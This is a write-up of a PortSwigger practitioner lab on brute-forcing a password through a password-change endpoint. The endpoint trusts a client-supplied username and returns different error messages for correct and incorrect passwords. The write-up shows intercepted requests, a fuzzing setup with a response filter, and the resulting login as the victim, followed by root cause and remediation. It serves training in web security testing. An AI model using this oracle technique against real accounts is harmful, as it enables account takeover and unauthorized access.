# Password Brute-Force via Password Change

**Difficulty:** Practitioner  
**Category:** Authentication Failures  
**Vulnerability:** Password Brute-Force via Password Change  
**Endpoint:** `POST /my-account/change-password`

## 1. Vulnerability Overview

The password change functionality allowed an authenticated user to specify another account's username through a user-controlled `username` parameter.

The application then validated the supplied current password against the specified account instead of restricting the operation to the authenticated user's own account.

Additionally, the endpoint returned different error messages depending on whether the supplied current password was correct.

This created a password-validation oracle that could be exploited to brute-force another user's current password.

Once the correct password was identified, it was possible to log in to the victim's account.

## 2. Initial Reconnaissance

Logged in using the provided credentials:

```text
Username: wiener
Password: peter
```

Navigated to the **My account** page and intercepted the password change request using Caido.

### Captured Request

```http
POST /my-account/change-password HTTP/1.1
Host: LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Cookie: session=VALID_SESSION

username=wiener&current-password=peter&new-password-1=test123&new-password-2=test123
```

### Important Parameters

| Parameter | Purpose |
|---|---|
| `username` | Identifies the account whose password is being changed |
| `current-password` | Supplies the account's existing password |
| `new-password-1` | Supplies the proposed new password |
| `new-password-2` | Confirms the proposed new password |

The `username` parameter was particularly interesting because it was directly controlled by the client.

## 3. Validation Behavior Analysis

Before attempting brute-force attacks, I investigated how the application validated the supplied passwords.

I used two different test cases against my own account.

### Test 1 — Incorrect Current Password

Submitted an incorrect current password while keeping the new passwords different.

```http
username=wiener&current-password=test23&new-password-1=test13&new-password-2=test456
```

**Response:**

```html
<p class=is-warning>Current password is incorrect</p>
```

This indicated that the current password validation had failed.

### Test 2 — Correct Current Password

Changed the current password to a known valid value.

```http
username=wiener&current-password=test123&new-password-1=test13&new-password-2=test456
```

**Response:**

```html
<p class=is-warning>New passwords do not match</p>
```

This was the important observation.

The application had moved beyond current-password validation and reached the new-password confirmation check.

### Observed Validation Order

The responses indicated that the application followed this validation sequence:

1. Identify the account using the supplied username.
2. Validate the current password.
3. Check whether the two new passwords match.
4. Update the password if all validations succeed.

This behavior exposed a useful validation oracle.

| Condition | Response |
|---|---|
| Incorrect current password | Current password is incorrect |
| Correct current password, mismatched new passwords | New passwords do not match |
| Correct current password, matching new passwords | Password change can proceed |

**Key observation:** Different error messages revealed whether the supplied current password was valid.

## 4. Identifying the Target Account

After understanding the validation behavior, I modified the `username` parameter to target Carlos.

```http
username=carlos&current-password=wrongpassword&new-password-1=test123&new-password-2=test456
```

The response contained:

```html
<p class=is-warning>Current password is incorrect</p>
```

However, another important detail appeared in the response:

```html
<p>Your username is: carlos</p>
```

This indicated that the application was processing the supplied username as the target account.

The authenticated session still belonged to Wiener, but changing the request parameter allowed me to test password candidates against Carlos.

## 5. Automated Password Brute-Force Using Caido

With the validation behavior understood, I automated the current-password parameter.

### Modified Request

```http
POST /my-account/change-password HTTP/1.1
Host: LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Cookie: session=VALID_SESSION

username=carlos&current-password=FUZZ&new-password-1=test13&new-password-2=test456
```

### Payload Configuration

- Target parameter: `current-password`
- Payload: PortSwigger candidate password list
- Account: `carlos`
- New passwords: Intentionally different

Candidate password list:

https://portswigger.net/web-security/authentication/auth-lab-passwords

### Why Keep the New Passwords Different?

I intentionally used two different new passwords:

```text
new-password-1=test13
new-password-2=test456
```

This ensured that even if the correct current password was discovered, the password update would fail at the confirmation stage.

The objective was only to identify the correct current password, not to change Carlos's password during enumeration.

### Caido Response Filter

I used the following filter:

```text
resp.raw.ncont:"Current password is incorrect"
```

The `ncont` operator filters responses that do not contain the specified text.

Therefore, responses containing the usual incorrect-current-password message were excluded.

This made it easier to identify responses that reached a different validation stage without manually opening every response.

## 6. Identifying the Correct Password

One interesting response appeared during automation.

### Matching Request

```http
POST /my-account/change-password HTTP/1.1
Host: LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded

username=carlos&current-password=monkey&new-password-1=test13&new-password-2=test456
```

### Response

```html
<p class=is-warning>New passwords do not match</p>
```

This was different from the normal incorrect-password response.

The supplied current password had passed validation, and the application had reached the new-password confirmation stage.

**Identified candidate password:**

```text
monkey
```

### Additional Response Comparison

The responses also showed a small Content-Length difference:

| Response | Content-Length |
|---|---:|
| Current password is incorrect | 3984 |
| New passwords do not match | 3981 |

Although the error-message difference was the primary indicator, Content-Length provided an additional way to distinguish the responses.

Content-Length should be treated as a secondary indicator because response sizes can vary for other reasons.

## 7. Manual Credential Verification

An automated result should not be treated as the final proof without verification.

I performed a separate login test:

1. Logged out of Wiener's account.
2. Navigated to the login page.
3. Entered Carlos's username.
4. Used the discovered password.

```text
Username: carlos
Password: monkey
```

Successfully accessed Carlos's **My account** page.

<details>
<summary>Final verification</summary>

**Result:** Lab solved successfully.

The discovered password was valid for Carlos's account, confirming the password-validation oracle and the account takeover impact.

</details>

## 8. Attack Flow

```text
Authenticate as Wiener
        |
        v
Capture password change request
        |
        v
Test incorrect current password
        |
        v
Observe "Current password is incorrect"
        |
        v
Test valid current password
        |
        v
Observe "New passwords do not match"
        |
        v
Change username parameter to Carlos
        |
        v
Automate current-password parameter
        |
        v
Filter responses without
"Current password is incorrect"
        |
        v
Identify candidate: monkey
        |
        v
Logout and manually authenticate as Carlos
        |
        v
Access Carlos's account
        |
        v
LAB SOLVED
```

## 9. Impact

An attacker could exploit this functionality to:

- Enumerate another user's current password through the password change endpoint.
- Perform automated password brute-force attacks against targeted accounts.
- Gain unauthorized access to victim accounts.
- Potentially access sensitive account information and perform actions using the victim's identity.

The overall impact can be account takeover.

## 10. Root Cause

The vulnerability resulted from multiple security weaknesses:

1. **User-controlled account selection:** The application trusted the supplied `username` parameter instead of restricting password changes to the authenticated account.
2. **Insufficient authorization:** The endpoint allowed password validation against another user's account.
3. **Password-validation oracle:** Different error messages revealed whether a supplied current password was correct.
4. **Insufficient brute-force protection:** The endpoint allowed repeated password guesses without effective restrictions.

## 11. Remediation

### 1. Derive the Account from the Authenticated Session

The server should identify the account using the authenticated session rather than trusting a client-supplied username.

For example:

```text
authenticated_user = session.user_id
```

Password changes should only apply to this authenticated account.

### 2. Enforce Server-Side Authorization

Never allow users to select another account for password validation or modification through a request parameter without proper authorization.

### 3. Prevent Password-Validation Oracles

Avoid exposing different error messages that reveal which password validation stage failed.

Use consistent external error responses and avoid leaking sensitive validation details through response behavior.

### 4. Implement Brute-Force Protection

Apply appropriate protections to password change endpoints:

- Per-account and per-IP rate limiting.
- Progressive delays between repeated failures.
- Monitoring and detection of suspicious password attempts.
- Appropriate step-up authentication where necessary.

Avoid relying exclusively on account lockouts because attackers could abuse them to cause denial-of-service conditions.

## 12. Key Learning Points

- Password change endpoints are part of the authentication attack surface.
- Always inspect client-controlled parameters, especially account identifiers such as `username`, `user_id`, and `email`.
- Establish a baseline using both valid and invalid credentials before automating tests.
- Understand the application's validation order.
- Different error messages can create password-validation oracles.
- Caido response filtering can quickly identify interesting responses during automation.
- Content-Length can provide supporting evidence when response bodies differ.
- Never rely exclusively on automated results; manually validate discovered credentials.
- Successful password validation does not necessarily mean a password was changed. Intentionally mismatching the new-password fields prevents an unintended update during this test.

**Final Takeaway:**

Authentication testing should not stop at the login endpoint. Password change, password reset, account recovery, and other supplementary authentication mechanisms can expose alternative paths for credential attacks and account takeover.
